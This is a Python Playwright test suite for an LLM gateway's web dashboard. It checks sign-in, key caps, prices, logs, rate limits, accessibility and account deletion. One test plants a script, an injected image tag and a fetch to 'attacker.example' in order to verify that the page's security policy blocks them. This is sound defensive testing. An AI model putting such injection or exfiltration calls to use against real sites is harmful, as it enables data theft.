"""Checkpoint 2: a new user does everything on the page, in a real browser.

Both programs are the real ones; GitHub and the providers are pretend ones. The browser reports
each breach of our security policy as an error, and any error fails the test.
"""

import os
import re
from collections.abc import Iterator
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, field
from pathlib import Path

import openai
import pytest
from playwright.sync_api import Browser, BrowserContext, Error, Page, expect, sync_playwright

from backend.control.page import FOLDER, PHOTOS
from backend.tests.customer import add_customer, gateway_settings, query
from backend.tests.database import check_books, prepare
from backend.tests.test_first_call import DOLLAR, HELLO
from backend.tests.test_login import settings
from experiments.common.processes import free_port, new_database, running_app, start_app, stop

AXE = Path(__file__).parents[2] / "frontend/node_modules/axe-core/axe.min.js"
KEY = "fake-key-of-ann"
MINE = """
SELECT count(*) AS calls, sum(charged_nanos)::bigint AS cost, sum(input_tokens) AS tokens_in,
    sum(output_tokens) AS tokens_out, sum(input_tokens + output_tokens) AS tokens
FROM calls JOIN gateway_keys g ON g.id = gateway_key_id WHERE g.name = 'my <b>app</b>'
"""
MANY = """
INSERT INTO calls (workspace_id, gateway_key_id, status, amount_nanos, charged_nanos, created_at)
SELECT workspace_id, id, 404, 0, 0, now() - n * interval '1 second'
FROM gateway_keys, generate_series(1, 60) n WHERE name = $1
"""
LAST_MONTH = """
INSERT INTO calls (workspace_id, gateway_key_id, provider, model, status, amount_nanos,
    charged_nanos, created_at)
SELECT workspace_id, id, 'openai', 'm', 200, 0, 1500000000,
    this_month()::timestamp AT TIME ZONE 'UTC' - interval '1 hour'
FROM gateway_keys WHERE name = $1
"""
SAID = """
INSERT INTO calls (workspace_id, provider_key_id, provider, model, status, amount_nanos,
    charged_nanos, requests_left, requests_limit)
SELECT k.workspace_id, k.id, k.provider, $2, 200, 0, 0, $3, $4
FROM provider_keys k JOIN users u ON u.workspace_id = k.workspace_id
WHERE k.provider = $1 ORDER BY k.created_at DESC LIMIT 1
"""
# Each page, and the link at the top that leads to it.
PAGES = {
    "Usage": "Dashboard",
    "Metrics": "Dashboard",
    "Rate limits": "Dashboard",
    "Logs": "Dashboard",
    "Apps": "Keys",
    "Provider keys": "Keys",
    "Prices": "Models",
    "Backups": "Models",
}


@dataclass
class Site:
    url: str
    gateway: str
    database: str

    def one(self, sql: str, *values) -> dict:
        """In a thread, because Playwright already runs an event loop in this one."""
        with ThreadPoolExecutor(1) as thread:
            return thread.submit(query, self.database, sql, *values).result()

    def call(self, key: str, model: str) -> str:
        client = openai.OpenAI(base_url=f"{self.gateway}/v1", api_key=key, max_retries=0)
        answer = client.chat.completions.create(model=model, messages=HELLO)
        return answer.choices[0].message.content or ""


@pytest.fixture
def chromium(site) -> Iterator[Browser]:
    """CHROMIUM names a browser for a coding agent's sandbox, where only one process may run."""
    named = os.environ.get("CHROMIUM")
    with sync_playwright() as playwright:
        try:
            if named:
                arguments = ["--single-process", "--no-zygote"]
                browser = playwright.chromium.launch(executable_path=named, args=arguments)
            else:
                browser = playwright.chromium.launch()
        except Error as problem:
            missing(f"no browser: {problem}")
        yield browser
        browser.close()


def missing(what: str) -> None:
    if os.environ.get("REQUIRE_BROWSER") == "1":
        pytest.fail(what)
    pytest.skip(f"{what}; see docs/guides/setup.md")


@pytest.fixture(scope="module")
def site(postgres_server, app_user) -> Iterator[Site]:
    if not (FOLDER / "index.html").exists() or not AXE.exists():
        missing("the page is not built")
    port = free_port()  # the page's address must be known before the program starts
    url = f"http://127.0.0.1:{port}"
    with (
        running_app("backend.tests.pretend_github:app") as github,
        running_app("backend.tests.pretend_provider:app") as provider,
        new_database(postgres_server) as database,
    ):
        ours = prepare(database, app_user)
        for known in ("openai", "groq"):
            add_customer(database, 1, ("m",), known)  # only for the prices
        with running_app(
            "backend.tests.pretend_gateway:app", 1, **gateway_settings(ours, provider)
        ) as gateway:
            more = {"LLM_GATEWAY_GATEWAY_URL": gateway}
            control = start_app(
                "backend.tests.pretend_control:app", port, 1, **settings(ours, github, url) | more
            )
            try:
                found = Site(url, gateway, database)
                # Somebody whose call is still there when others have deleted theirs.
                found.call(add_customer(database, DOLLAR).gateway_key, "openai/m")
                yield found
            finally:
                stop(control)
        check_books(database)


@dataclass
class Person:
    page: Page
    context: BrowserContext
    errors: list[str] = field(default_factory=list)

    def open(self, name: str) -> None:
        if name == "Account":
            self.open_menu(name)
        else:
            part = PAGES[name]
            top = self.page.get_by_role("navigation", name="Main")
            top.get_by_role("link", name=part, exact=True).click()
            side = self.page.get_by_role("navigation", name=part)
            side.get_by_role("link", name=name, exact=True).click()
        expect(self.page.get_by_role("heading", level=1, name=name)).to_be_visible()

    def open_menu(self, name: str) -> None:
        self.press("Your account")
        self.page.locator("#menu").get_by_role("link", name=name).click()

    def press(self, name: str) -> None:
        self.page.get_by_role("button", name=name).click()

    def fill(self, name: str, text: str) -> None:
        self.page.get_by_label(name).fill(text)

    def add_key(self, provider: str, cap: str | None) -> None:
        self.open("Provider keys")
        form = self.page.get_by_role("form", name="Add a provider key")
        form.get_by_label("Provider").select_option(label=provider)
        form.get_by_label("Key", exact=True).fill(KEY)
        if cap:
            form.get_by_label("Yes, it is a paid key").check()
            form.get_by_label("Cap for each month").fill(cap)
        else:
            form.get_by_label("No, it is a free key").check()
        form.get_by_role("button", name="Add key").click()
        expect(self.page.get_by_role("article", name=provider)).to_be_visible()

    def make_app(self, name: str) -> str:
        self.open("Apps")
        self.fill("Name of the app", name)
        self.press("Make key")
        shown = self.page.get_by_role("region", name=f"The key of {name}")
        return shown.locator("code").first.inner_text()


def photo_of(name: str) -> dict:
    """In place of GitHub. The photo of "dan" is missing."""
    if name == "dan":
        return {"status": 404}
    return {"path": FOLDER / "favicon.svg", "content_type": "image/svg+xml"}


@pytest.fixture
def somebody(chromium, site) -> Iterator:
    made: list[Person] = []

    def make(name: str, **more) -> Person:
        context = chromium.new_context(
            base_url=site.url, extra_http_headers={"X-Person": name}, **more
        )
        context.set_default_timeout(10_000)
        context.route(f"{PHOTOS}**", lambda route: route.fulfill(**photo_of(name)))
        person = Person(context.new_page(), context)
        person.page.on("pageerror", lambda error: person.errors.append(str(error)))
        # A 401 is no mistake: so the page learns that nobody is signed in.
        person.page.on(
            "console",
            lambda said: (
                person.errors.append(said.text)
                if said.type == "error" and "status of 4" not in said.text
                else None
            ),
        )
        made.append(person)
        person.page.goto("/")
        person.page.get_by_role("link", name="Continue with GitHub").click()
        expect(person.page.get_by_role("heading", level=1, name="Usage")).to_be_visible()
        return person

    yield make
    for person in made:
        person.context.close()
        assert person.errors == []


def test_a_new_user_does_everything_on_the_page(somebody, site):
    ann = somebody("ann")
    page: Page = ann.page
    expect(page.get_by_role("heading", name="Make your first call")).to_be_visible()

    # Who is signed in, with the name as plain text.
    ann.press("Your account")
    menu = page.locator("#menu")
    for text in ("Ann <b>Example</b>", "@ann", "ann@example.com"):
        expect(menu.get_by_text(text, exact=True)).to_be_visible()
    photo = menu.locator("img")
    page.wait_for_function("img => img.complete && img.naturalWidth", arg=photo.element_handle())
    page.keyboard.press("Escape")

    # A paid key with a cap, and an app that uses it.
    ann.add_key("OpenAI", "0.50")
    expect(page.get_by_role("article", name="OpenAI")).to_contain_text("$0.00 of $0.50")
    assert KEY not in page.content()
    app = ann.make_app("my <b>app</b>")  # a name is only text
    ann.press("I have copied it")
    assert app not in page.content()
    assert site.call(app, "openai/m")
    with pytest.raises(openai.BadRequestError, match="no price"):
        site.call(app, "openai/brand-new")

    # A price for a model that nobody knows. Then it works.
    ann.open("Prices")
    ann.fill("Search", "openai/m")
    expect(page.get_by_role("row", name="openai/m ")).to_contain_text("$0.15")
    ann.fill("Model, as the provider writes it", "brand-new")
    ann.fill("Input, dollars for a million tokens", "2.50")
    ann.fill("Output, dollars for a million tokens", "ten")
    ann.press("Save price")
    expect(page.get_by_text("Enter an amount in dollars, such as 0.25.")).to_be_visible()
    ann.fill("Output, dollars for a million tokens", "10")
    ann.press("Save price")
    expect(page.get_by_text("Saved your price for openai/brand-new.")).to_be_visible()
    saved = site.one("SELECT * FROM own_prices WHERE model = 'brand-new'")
    assert saved["input_nanos_per_million"] == 2_500_000_000
    assert site.call(app, "openai/brand-new")

    # A backup, but only after Ann agreed that its company gets the text.
    ann.add_key("Groq", None)
    expect(page.get_by_role("article", name="Groq")).to_contain_text("Marked free")
    ann.open("Backups")
    page.get_by_role("combobox", name="Model").fill("openai/m")
    page.get_by_label("Backup", exact=True).fill("groq/m")
    use = page.get_by_role("button", name="Use this backup")
    expect(use).to_be_disabled()
    page.get_by_label("Groq may get these texts").check()
    use.click()
    expect(page.get_by_role("cell", name="groq/m")).to_be_visible()

    # The dashboard says what the database says.
    ann.open("Usage")
    truth = site.one(MINE)
    total = page.get_by_role("region", name="Cost for each app").get_by_role("row", name="All")
    expect(total.get_by_role("cell").nth(0)).to_have_text(str(truth["calls"]))
    exact = f"${truth['cost'] / 10**9:.9f}".rstrip("0")
    expect(total.get_by_title(exact).first).to_be_visible()
    expect(page.get_by_role("rowheader", name="my <b>app</b>")).to_be_visible()
    page.get_by_text("Activity", exact=True).click()
    tokens = page.get_by_role("figure").filter(has_text="Tokens for each day")
    tokens.get_by_text("Show as a table").click()
    today = tokens.get_by_role("row").last.get_by_role("cell")
    expect(today).to_have_text(
        [f"{truth[name]:,}" for name in ("tokens_out", "tokens_in", "tokens")]
    )

    # A cap that is reached is shown, and holds.
    ann.open("Provider keys")
    ann.press("Change cap of OpenAI")
    ann.fill("Cap for each month", "0.000001")
    ann.press("Save")
    expect(page.get_by_text("Cap reached. Paid calls are refused.")).to_be_visible()
    with pytest.raises(openai.APIStatusError, match="spending cap"):
        site.call(app, "openai/m")

    # Each call has its row, the newest first, and a failed one says why.
    ann.open("Logs")
    rows = page.get_by_role("region", name="Calls").locator("tbody tr")
    expect(rows).to_have_count(site.one(MINE)["calls"])
    expect(rows.first).to_contain_text("402")
    expect(rows.first).to_contain_text("The cap was reached")
    page.get_by_label("Model").select_option("openai/brand-new")
    expect(rows).to_have_count(1)
    expect(rows.first).to_contain_text("my <b>app</b>")
    page.get_by_label("Errors only").check()
    expect(page.get_by_text("No call fits these filters.")).to_be_visible()

    # Cancelling asks first.
    ann.open("Apps")
    ann.press("Cancel key of my <b>app</b>")
    ann.press("Keep it")
    ann.press("Cancel key of my <b>app</b>")
    ann.press("Cancel the key")
    expect(page.get_by_text(re.compile("^Cancelled "))).to_be_visible()
    with pytest.raises(openai.AuthenticationError):
        site.call(app, "groq/m")

    ann.open("Account")
    changes = page.get_by_role("region", name="Changes").get_by_role("row")
    expect(changes).to_have_count(1 + 7)
    page.get_by_role("button", name="Delete the account").click()
    last = page.get_by_role("button", name="Delete everything")
    expect(last).to_be_disabled()
    ann.fill('Type "delete" to go on', "delete")
    last.click()
    expect(page.get_by_role("link", name="Continue with GitHub")).to_be_visible()
    assert site.one("SELECT count(*) FROM users") == {"count": 0}


def test_every_page_is_accessible_in_light_and_dark_and_on_a_phone(somebody, site):
    ben = somebody("ben")
    ben.add_key("OpenAI", "1")
    ben.add_key("Groq", None)
    app = ben.make_app("a rather long name for an app that somebody uses every day")
    for model in ("openai/m", "groq/m"):
        site.call(app, model)
    with pytest.raises(openai.NotFoundError):
        site.call(app, "unknown/m")  # so that the pages show an error too
    page = ben.page
    ben.open("Backups")
    page.get_by_role("combobox", name="Model").fill("openai/m")
    page.get_by_label("Backup", exact=True).fill("groq/m")
    page.get_by_label("Groq may get these texts").check()
    ben.press("Use this backup")
    expect(page.get_by_role("cell", name="groq/m")).to_be_visible()
    ben.open("Rate limits")
    page.get_by_role("combobox", name="Model").fill("gemini/a-model")
    page.get_by_label("Calls a minute").fill("10")
    page.get_by_label("Tokens a minute").fill("250K")
    ben.press("Save the limits")
    expect(page.get_by_text("0 of 250,000")).to_be_visible()
    source = AXE.read_text()

    def check(name: str) -> None:
        page.evaluate(source)
        found = page.evaluate("async () => (await axe.run()).violations")
        told = [(v["id"], [n["html"][:200] for n in v["nodes"]]) for v in found]
        assert told == [], (name, width, scheme)
        wide = page.evaluate("document.documentElement.scrollWidth")
        assert wide <= width, f"{name} is {wide} wide"

    for width, scheme in ((1280, "light"), (1280, "dark"), (320, "light")):
        page.set_viewport_size({"width": width, "height": 800})
        page.emulate_media(color_scheme=scheme, reduced_motion="reduce")
        for name in (*PAGES, "Account"):
            ben.open(name)
            expect(page.locator(".loading")).to_have_count(0)
            if name == "Provider keys":
                page.get_by_role("button", name="Change cap of OpenAI").click()
            if name == "Usage":  # it has two views
                check(name)
                page.get_by_text("Activity", exact=True).click()
                expect(page.get_by_text("Tokens for each day").first).to_be_visible()
                name = "Activity"
            check(name)
        ben.press("Your account")
        check("menu")
        page.keyboard.press("Escape")


def test_older_and_newer_calls(somebody, site):
    cat = somebody("cat")
    cat.make_app("busy")
    site.one(MANY, "busy")
    cat.open("Logs")
    rows = cat.page.get_by_role("region", name="Calls").locator("tbody tr")
    newer, older = (cat.page.get_by_role("button", name=name) for name in ("Newer", "Older"))
    expect(rows).to_have_count(50)
    expect(newer).to_be_disabled()
    older.focus()
    cat.page.keyboard.press("Enter")
    expect(rows).to_have_count(10)
    expect(older).to_be_disabled()
    newer.click()
    expect(rows).to_have_count(50)
    older.click()
    expect(rows).to_have_count(10)
    cat.page.get_by_label("App").select_option("busy")  # a filter begins with the newest again
    expect(rows).to_have_count(50)

    # The same calls, all refused, in short steps of time.
    cat.open("Metrics")
    chart = cat.page.get_by_role("figure").filter(has_text="Calls by result")
    expect(chart).to_contain_text("Refused (404)")
    for period in ("6 hours", "24 hours", "7 days", "30 minutes"):
        cat.page.get_by_text(period, exact=True).click()
        chart.get_by_text("Show as a table").click()
        counts = chart.get_by_role("row").get_by_role("cell").nth(-1)
        expect(counts).to_be_visible()
        cells = chart.locator("tbody td:last-child").all_inner_texts()
        assert sum(int(each) for each in cells) == 60, period


def test_another_month(somebody, site):
    """The list goes back to the first call, and keeps its place while a month loads."""
    dan = somebody("dan")
    page = dan.page
    dan.make_app("old")
    site.one(LAST_MONTH, "old")
    dan.open("Logs")
    dan.open("Usage")
    month = page.get_by_label("Month")
    expect(month.locator("option")).to_have_count(2)
    expect(page.get_by_text("No calls in this month.")).to_be_visible()
    month.select_option(index=1)
    costs = page.get_by_role("region", name="Cost for each app")
    expect(costs.get_by_role("row", name="old")).to_contain_text("$1.50")
    expect(month.locator("option")).to_have_count(2)
    month.select_option(index=0)
    expect(page.get_by_text("No calls in this month.")).to_be_visible()


def test_the_keyboard_is_enough(somebody):
    cat = somebody("cat")
    page = cat.page

    def tab_to(role: str, name: str) -> None:
        wanted = page.get_by_role(role, name=name, exact=True)
        for _ in range(40):
            page.keyboard.press("Tab")
            if wanted.evaluate("each => each === document.activeElement"):
                return
        raise AssertionError(f"the keyboard does not reach {name}")

    tab_to("link", "Skip to the content")
    page.keyboard.press("Enter")
    expect(page.get_by_role("heading", level=1)).to_be_focused()
    page.goto("/#/apps")
    expect(page.get_by_role("heading", level=1, name="Apps")).to_be_visible()
    tab_to("textbox", "Name of the app")
    page.keyboard.type("typed")
    page.keyboard.press("Enter")
    cancel = page.get_by_role("button", name="Cancel key of typed")
    expect(cancel).to_be_visible()
    cancel.focus()
    page.keyboard.press("Enter")
    expect(page.get_by_role("button", name="Keep it")).to_be_focused()  # the harmless one


def test_a_planted_script_does_not_run_and_cannot_send_anything(somebody):
    person = somebody("ann")
    page = person.page
    blocked = page.evaluate(
        """async () => {
            const seen = [];
            document.addEventListener(
                "securitypolicyviolation", each => seen.push(each.effectiveDirective)
            );
            const script = document.createElement("script");
            try { script.text = "window.ran = true"; document.head.append(script); }
            catch { seen.push("text"); }
            try { document.body.insertAdjacentHTML("beforeend", "<img src=x>"); }
            catch { seen.push("html"); }
            await fetch("https://attacker.example/").catch(() => seen.push("fetch"));
            await new Promise(done => setTimeout(done, 0));
            return { seen, ran: window.ran === true };
        }"""
    )
    assert blocked["ran"] is False
    assert {"text", "html", "fetch", "connect-src"} <= set(blocked["seen"])
    assert page.evaluate("localStorage.length + sessionStorage.length") == 0
    assert page.evaluate("document.cookie") == ""  # no script can read the session
    assert person.errors  # the browser did complain
    person.errors.clear()


def test_the_form_sends_the_provider_that_it_shows(somebody, site):
    person = somebody("dan")
    person.add_key("Groq", None)  # not the first one of the list
    form = person.page.get_by_role("form", name="Add a provider key")
    shown = form.get_by_label("Provider").evaluate("each => each.selectedOptions[0].label")
    assert shown == "OpenAI"
    form.get_by_label("Key", exact=True).fill(KEY)
    form.get_by_label("No, it is a free key").check()
    form.get_by_role("button", name="Add key").click()
    expect(person.page.get_by_role("article", name=shown)).to_be_visible()

    # Both keys on the page of limits: the closest one is first, and what is not told is said.
    person.open("Rate limits")
    expect(person.page.get_by_text("No calls in the last 24 hours.")).to_be_visible()
    for provider, model, left in (("groq", "far", 90), ("groq", "near", 5), ("openai", "m", None)):
        site.one(SAID, provider, model, left, left and 100)
    person.press("Refresh")
    rows = person.page.get_by_role("region", name="Rate limits").locator("tbody tr")
    expect(rows).to_have_count(3)
    expect(rows.nth(0)).to_contain_text("groq/near")
    expect(rows.nth(0)).to_contain_text("95 of 100")
    expect(rows.nth(0)).to_contain_text("for each day")
    expect(rows.nth(0).get_by_role("meter")).to_have_attribute("aria-valuenow", "95")
    expect(rows.nth(1)).to_contain_text("10 of 100")
    dot = "each => getComputedStyle(each, '::before').content"  # the dot of a good call in the logs
    assert rows.nth(1).get_by_role("meter").evaluate(dot) == "none"
    expect(rows.nth(2)).to_contain_text("OpenAI did not send its limits.")

    # Gemini sends none, so the user copies them.
    person.add_key("Gemini", None)
    site.one(SAID, "gemini", "g", None, None)
    person.open("Rate limits")
    gemini = rows.filter(has_text="gemini/g")
    gemini.get_by_role("button", name="Enter them").click()
    form = person.page.get_by_role("form", name="Enter the limits of a model")
    expect(form.get_by_label("Model")).to_have_value("gemini/g")
    form.get_by_label("Calls a day").fill("a lot")
    expect(form.get_by_text("Write a whole number")).to_be_visible()
    expect(form.get_by_role("button", name="Save the limits")).to_be_disabled()
    form.get_by_label("Calls a day").fill("20")
    form.get_by_label("Tokens a minute").fill("250K")
    form.get_by_role("button", name="Save the limits").click()
    expect(gemini).to_contain_text("1 of 20")
    expect(gemini).to_contain_text("0 of 250,000")
    expect(gemini).to_contain_text("since midnight in California")
    gemini.get_by_role("button", name="Remove").click()
    gemini.get_by_role("button", name="Remove the limits").click()
    expect(gemini).to_contain_text("Gemini did not send its limits.")
    published = person.page.get_by_role("region", name="What each provider publishes")
    expect(published.get_by_role("row", name="NVIDIA")).to_contain_text("40 calls a minute")
    expect(published.locator("tbody tr")).to_have_count(6)
    expect(published.get_by_text("We have not looked this up.")).to_have_count(0)

    # NVIDIA publishes no prices, and its models are listed all the same.
    person.open("Prices")
    person.page.get_by_label("Provider").first.select_option("nvidia")
    models = person.page.get_by_role("region", name="Models").locator("tbody tr")
    expect(models.first).to_contain_text("No price published")
    expect(models).to_have_count(17)


def test_a_login_that_ended_leads_to_the_start(somebody, site):
    person = somebody("ann")
    # Otherwise a request of the first page can find out first, and the menu is gone.
    person.page.wait_for_load_state("networkidle")
    site.one("DELETE FROM sessions")
    person.open_menu("Account")
    expect(person.page.get_by_role("link", name="Continue with GitHub")).to_be_visible()


def test_a_refused_change_says_why(somebody):
    person = somebody("cat")
    person.open("Backups")
    person.page.get_by_role("combobox", name="Model").fill("openai/m")
    person.page.get_by_label("Backup", exact=True).fill("openai/n")
    expect(person.page.get_by_text("Choose another provider.")).to_be_visible()
    person.page.get_by_label("Backup", exact=True).fill("groq/m")
    person.page.get_by_label("Groq may get these texts").check()
    expect(person.page.get_by_text("There is no Groq key yet.")).to_be_visible()
    person.press("Use this backup")
    expect(person.page.get_by_text("Not used: there is no key")).to_be_visible()

    # What only the program can know is shown as it says it.
    person.open("Prices")
    person.fill("Model, as the provider writes it", "with spaces")
    person.fill("Input, dollars for a million tokens", "1")
    person.fill("Output, dollars for a million tokens", "1")
    person.press("Save price")
    expect(person.page.get_by_role("alert")).to_be_visible()


def test_the_sign_in_page_and_the_menu(somebody, site):
    """Accessible without a login too, with our own fonts, and signing out works from the menu."""
    person = somebody("dan")
    page = person.page
    account = page.get_by_role("button", name="Your account")
    expect(account.locator("svg")).to_be_visible()  # an icon in place of a missing photo
    account.click()
    expect(page.get_by_role("link", name="Account")).to_be_visible()
    expect(page.locator("#menu").get_by_text("dan", exact=True)).to_be_visible()
    page.keyboard.press("Escape")
    expect(page.get_by_role("link", name="Account")).to_be_hidden()
    page.goto("/#/overview")  # an old bookmark
    expect(page.get_by_role("heading", level=1, name="Usage")).to_be_visible()

    # A chosen theme stays, on every page. Choosing the system's one stores nothing.
    ground = "getComputedStyle(document.documentElement).backgroundColor"
    light = page.evaluate(ground)
    person.press("Use the dark theme")
    dark = page.evaluate(ground)
    assert light != dark
    page.reload()
    expect(page.get_by_role("button", name="Use the light theme")).to_be_visible()
    assert page.evaluate(ground) == dark
    page.goto("/login/github/callback")  # the page about a problem with the sign-in
    expect(page.get_by_role("heading", name="You are not signed in")).to_be_visible()
    assert page.evaluate("getComputedStyle(document.body).backgroundColor") == dark
    page.goto("/")

    person.press("Your account")
    page.get_by_role("button", name="Sign out").click()
    enter = page.get_by_role("link", name="Continue with GitHub")
    expect(enter).to_be_visible()
    assert page.evaluate(ground) == dark
    person.press("Use the light theme")
    assert page.evaluate(ground) == light
    assert page.evaluate("localStorage.length") == 0
    source = AXE.read_text()
    for width, scheme in ((1280, "light"), (1280, "dark"), (320, "light")):
        page.set_viewport_size({"width": width, "height": 800})
        page.emulate_media(color_scheme=scheme, reduced_motion="reduce")
        logo = enter.locator("img")
        # The button is dark in light mode, so the logo changes to the other official file.
        colour = "black" if scheme == "dark" else "white"
        page.wait_for_function(
            "([img, name]) => img.complete && img.naturalWidth && img.currentSrc.includes(name)",
            arg=[logo.element_handle(), colour],
        )
        page.evaluate(source)
        found = page.evaluate("async () => (await axe.run()).violations")
        assert [(v["id"], [n["html"][:200] for n in v["nodes"]]) for v in found] == []
        assert page.evaluate("document.documentElement.scrollWidth") <= width
    page.evaluate("document.fonts.ready.then(() => null)")
    fonts = page.evaluate("[...document.fonts].map(font => [font.family, font.status])")
    loaded = {name.strip('"') for name, status in fonts if status == "loaded"}
    assert loaded == {"Inter Variable", "Space Grotesk Variable"}
